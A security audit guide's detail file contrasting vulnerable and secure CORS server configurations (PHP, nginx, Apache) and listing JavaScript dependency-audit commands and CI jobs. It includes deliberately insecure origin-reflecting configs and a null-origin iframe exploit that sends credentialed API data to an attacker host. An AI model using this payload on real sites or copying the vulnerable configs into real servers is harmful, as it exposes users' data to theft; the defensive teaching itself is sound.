<!-- SPDX-License-Identifier: CC-BY-SA-4.0 -->
<!-- SPDX-FileCopyrightText: Lufox Digital GmbH -->

# Frontend Security — CORS Server Configs and Dependency CI

Detail file for `frontend-security.md`. Open it when auditing server CORS
configuration or the JavaScript dependency pipeline and you need the full
vulnerable/secure configurations. The main document holds the rules and
detection patterns.

## 5. CORS Server Configurations

Vulnerable — origin reflected verbatim with credentials (PHP, nginx, Apache):

```php
<?php
header('Access-Control-Allow-Origin: ' . $_SERVER['HTTP_ORIGIN']);
header('Access-Control-Allow-Credentials: true');
header('Access-Control-Allow-Methods: GET, POST, OPTIONS');
```

```nginx
location /api/ {
    if ($http_origin) {
        add_header 'Access-Control-Allow-Origin' $http_origin;
        add_header 'Access-Control-Allow-Credentials' 'true';
    }
}
```

```apache
<IfModule mod_headers.c>
    SetEnvIf Origin ".*" ORIGIN=$0
    Header set Access-Control-Allow-Origin "%{ORIGIN}e"
    Header set Access-Control-Allow-Credentials "true"
</IfModule>
```

Null-origin exploitation: a sandboxed iframe sends `Origin: null`; if the
server whitelists `null` with credentials, the response is readable
cross-origin and can be exfiltrated:

```html
<iframe sandbox="allow-scripts" srcdoc="
  <script>
    fetch('https://victim.com/api/user', { credentials: 'include' })
      .then(r => r.json())
      .then(data => {
        new Image().src = 'https://attacker.com/steal?d=' + JSON.stringify(data);
      });
  </script>
"></iframe>
```

Secure — strict allowlist, `Vary: Origin`, preflight handling:

```php
<?php
$allowedOrigins = ['https://app.example.com', 'https://admin.example.com'];
$origin = $_SERVER['HTTP_ORIGIN'] ?? '';

if (in_array($origin, $allowedOrigins, true)) {
    header('Access-Control-Allow-Origin: ' . $origin);
    header('Access-Control-Allow-Credentials: true');
    header('Access-Control-Allow-Methods: GET, POST, OPTIONS');
    header('Access-Control-Allow-Headers: Content-Type, Authorization');
    header('Access-Control-Max-Age: 86400');
    header('Vary: Origin'); // critical: prevents cache poisoning
}

if ($_SERVER['REQUEST_METHOD'] === 'OPTIONS') {
    http_response_code(in_array($origin, $allowedOrigins, true) ? 204 : 403);
    exit;
}
```

```nginx
map $http_origin $cors_origin {
    default "";
    "https://app.example.com" $http_origin;
    "https://admin.example.com" $http_origin;
}

location /api/ {
    if ($cors_origin) {
        add_header 'Access-Control-Allow-Origin' $cors_origin always;
        add_header 'Access-Control-Allow-Credentials' 'true' always;
        add_header 'Access-Control-Allow-Methods' 'GET, POST, OPTIONS' always;
        add_header 'Access-Control-Allow-Headers' 'Content-Type, Authorization' always;
        add_header 'Vary' 'Origin' always;
    }

    if ($request_method = 'OPTIONS') {
        add_header 'Access-Control-Max-Age' 86400;
        add_header 'Content-Length' 0;
        return 204;
    }
}
```

```apache
<IfModule mod_headers.c>
    SetEnvIf Origin "^https://(app|admin)\.example\.com$" ORIGIN=$0
    Header set Access-Control-Allow-Origin "%{ORIGIN}e" env=ORIGIN
    Header set Access-Control-Allow-Credentials "true" env=ORIGIN
    Header set Access-Control-Allow-Methods "GET, POST, OPTIONS" env=ORIGIN
    Header set Vary "Origin"
</IfModule>
```

## 6. JavaScript Dependency Auditing and CI

```bash
npm audit
npm audit --omit=dev      # only production dependencies (--production in older npm)
npm audit fix             # auto-fix where possible
npm audit fix --force     # force major version bumps (review changes!)

yarn audit                # yarn v1
yarn audit --level critical
yarn npm audit            # yarn v2+/berry

pnpm audit
pnpm audit --production
```

Supply-chain tooling:

| Tool | Capability |
|------|-----------|
| `npm audit` / `yarn audit` | Known-vulnerability database (GitHub Advisory DB) |
| Snyk | Vulnerability scanning, fix PRs, license compliance |
| Socket.dev | Supply-chain attacks: typosquatting, install scripts, obfuscated code, network access |
| Renovate / Dependabot | Automated dependency-update PRs |
| `npm-audit-resolver` | Track audit exceptions and resolutions |

Lock-file-strict installs (§6):

```bash
npm ci                            # fails if lock file is out of sync
yarn install --frozen-lockfile    # yarn v1
yarn install --immutable          # yarn v2+
```

CI examples:

```yaml
# GitHub Actions
name: Security Audit
on: [push, pull_request]
jobs:
  audit:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with:
          node-version: '20'
      - run: npm ci
      - run: npm audit --audit-level=high
      - name: Socket.dev analysis
        uses: SocketDev/socket-security-action@v1
```

```yaml
# GitLab CI
dependency_audit:
  stage: test
  image: node:20
  script:
    - npm ci
    - npm audit --audit-level=high
  allow_failure: false
```
